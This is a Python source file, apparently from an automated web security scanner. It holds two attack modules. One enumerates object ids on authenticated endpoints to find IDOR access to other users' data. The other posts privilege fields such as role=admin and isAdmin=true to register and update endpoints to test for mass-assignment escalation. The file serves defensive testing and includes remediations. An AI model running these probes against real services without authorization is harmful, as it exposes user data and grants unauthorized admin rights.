"""Authenticated authorization modules: IDOR differential and mass assignment.

These require the authenticated session (``ctx.session``) and fail silently
when it is absent, since they are meaningless unauthenticated.
"""

from __future__ import annotations

import base64
import json
import re

from ..attack import AttackContext, AttackModule, register
from ..findings import Evidence, Finding

# Paths that imply per-user resources (horizontal IDOR surface).
_USER_RESOURCE_RE = re.compile(
    r"/(basket|baskets|order|orders|card|cards|address|addresses|delivery|"
    r"deliveries|message|messages|comment|comments|invoice|invoices|wallet|"
    r"profile|user|users|account|payment|payments|feedback|feedbacks)(/|$)",
    re.I,
)
# Fields that identify the owner of an object in a response body.
_OWNER_FIELDS = ("UserId", "userId", "user_id", "ownerId", "owner_id", "id", "email")


def _my_user_id(ctx: AttackContext) -> int | None:
    """Best-effort: recover this session's own user id from the JWT or whoami."""
    sess = getattr(ctx, "session", None)
    if sess is not None and sess.jwt:
        try:
            parts = sess.jwt.split(".")
            payload = json.loads(_b64url_decode(parts[1]))
            data = payload.get("data", payload)
            if isinstance(data, dict) and isinstance(data.get("id"), int):
                return data["id"]
        except Exception:
            pass
    # Fall back to whoami.
    r = ctx.client.get(ctx.client.base_url + "/rest/user/whoami",
                       headers=sess.auth_headers if sess else {})
    if r is not None and r.status_code == 200:
        try:
            return r.json().get("user", {}).get("id")
        except Exception:
            pass
    return None


def _b64url_decode(s: str) -> bytes:
    s += "=" * (-len(s) % 4)
    return base64.urlsafe_b64decode(s)


def _owner_ids(body: str) -> set[int]:
    """Extract integer owner ids present in a response body."""
    ids: set[int] = set()
    for f in _OWNER_FIELDS:
        for m in re.finditer(rf'"{re.escape(f)}"\s*:\s*(\d+)', body):
            ids.add(int(m.group(1)))
    return ids


@register
class AuthIDOR(AttackModule):
    name = "idor_auth"
    description = "Authenticated horizontal IDOR (access other users' objects)."
    category = "broken-access-control"
    owasp = ["A01"]
    default_severity = "high"

    def run(self, ctx: AttackContext) -> list[Finding]:
        findings: list[Finding] = []
        sess = getattr(ctx, "session", None)
        if sess is None or not sess.authenticated:
            return findings
        my_id = _my_user_id(ctx)
        base = ctx.client.base_url.rstrip("/")

        # Numeric-resource endpoints, e.g. /rest/basket/1 or /api/Users/1.
        candidates: set[str] = set()
        for ep in ctx.endpoints:
            if _USER_RESOURCE_RE.search(ep):
                candidates.add(ep)
        for path in ("/rest/basket", "/api/Users", "/api/Addresss", "/api/Cards",
                     "/api/BasketItems", "/rest/order-history", "/api/Deliverys"):
            candidates.add(path)

        for ep in sorted(candidates):
            ep = "/" + ep.strip("/")
            # Verify the collection is auth-gated (unauth != 200).
            unauth = ctx.client.get(f"{base}{ep}")
            if unauth is None or unauth.status_code == 200:
                continue  # public or unknown; not a horizontal-IDOR signal
            # Probe a small id range; flag when a DIFFERENT owner's object is returned.
            seen_owners: set[int] = set()
            foreign = False
            proof = None
            for n in range(1, 8):
                url = f"{base}{ep}/{n}"
                r = ctx.client.get(url, headers=sess.auth_headers)
                if r is None or r.status_code != 200:
                    continue
                owners = _owner_ids(r.text)
                # Owner evidence that is not ours and not the enumerator index.
                foreign_owners = {o for o in owners if o != my_id}
                if foreign_owners:
                    foreign = True
                    seen_owners |= foreign_owners
                    proof = (url, r.text[:300])
            if foreign:
                findings.append(Finding(confidence="confirmed", 
                    title="Authenticated horizontal IDOR (confirmed)",
                    severity="high",
                    category="broken-access-control",
                    endpoint=f"{base}{ep}/{{id}}",
                    description=(
                        f"An authenticated request to `{ep}/<id>` returned objects owned by "
                        f"other users (owner ids {sorted(seen_owners)[:6]}). Objects are not "
                        "authorized per-owner, so any user can read or modify other users' data."
                    ),
                    remediation="Authorize every object access against the authenticated user's ownership; never trust the id alone.",
                    evidence=Evidence(method="GET", url=proof[0] if proof else f"{base}{ep}/1",
                                      status=200, response_headers={},
                                      response_body=proof[1] if proof else ""),
                    tags=["idor", "broken-access-control", "authenticated"],
                ))
        return findings


MASS_ASSIGN_FIELDS = {
    "role": "admin",
    "isAdmin": True,
    "admin": True,
    "is_admin": True,
    "isActive": True,
    "accessLevel": 99,
    "permissions": ["*"],
    "email_verified": True,
}


@register
class MassAssignment(AttackModule):
    name = "mass_assignment"
    description = "Mass-assignment privilege escalation (role/isAdmin in request body)."
    category = "broken-access-control"
    owasp = ["A01", "A04"]
    default_severity = "high"

    def run(self, ctx: AttackContext) -> list[Finding]:
        findings: list[Finding] = []
        base = ctx.client.base_url.rstrip("/")
        # Register/update endpoints (POST/PUT).
        targets = []
        for s in ctx.surface:
            if s.get("method", "").upper() in ("POST", "PUT") and re.search(
                r"register|signup|users?$|profile|account|update", s.get("path", ""), re.I):
                targets.append(("/" + s["path"].strip("/"), s.get("params") or []))
        for ep in ctx.endpoints:
            if re.search(r"register|signup", ep, re.I):
                targets.append(("/" + ep.strip("/"), ["email", "password"]))

        for path, params in targets[:6]:
            # Baseline fields from the discovered params, plus the privilege overrides.
            base_fields = {p: "robo.test@example.com" if "mail" in p else "password123" for p in params[:4]}
            body = {**base_fields, **MASS_ASSIGN_FIELDS}
            url = f"{base}{path}"
            r = ctx.client.post(url, json=body)
            if r is None:
                continue
            txt = r.text
            # Privilege escalation proved when the created/updated object reflects
            # an elevated role we injected.
            elevated = re.search(r'"role"\s*:\s*"admin"', txt) or re.search(
                r'"(isAdmin|admin|is_admin)"\s*:\s*true', txt)
            if elevated and r.status_code < 300:
                findings.append(Finding(confidence="confirmed", 
                    title="Mass assignment — privilege escalation (confirmed)",
                    severity="critical",
                    category="broken-access-control",
                    endpoint=url,
                    description=(
                        f"Sending `role=admin`/`isAdmin=true` to `{path}` created or updated a "
                        "record whose response reflects the elevated privilege — the API accepts "
                        "unintended fields and trusts them."
                    ),
                    remediation="Allow-list writable fields; never bind role/privilege fields from client input.",
                    evidence=Evidence(method="POST", url=url, status=r.status_code,
                                      request_body=json.dumps(body), response_headers=dict(r.headers),
                                      response_body=txt[:400]),
                    tags=["mass-assignment", "privilege-escalation"],
                ))
        return findings
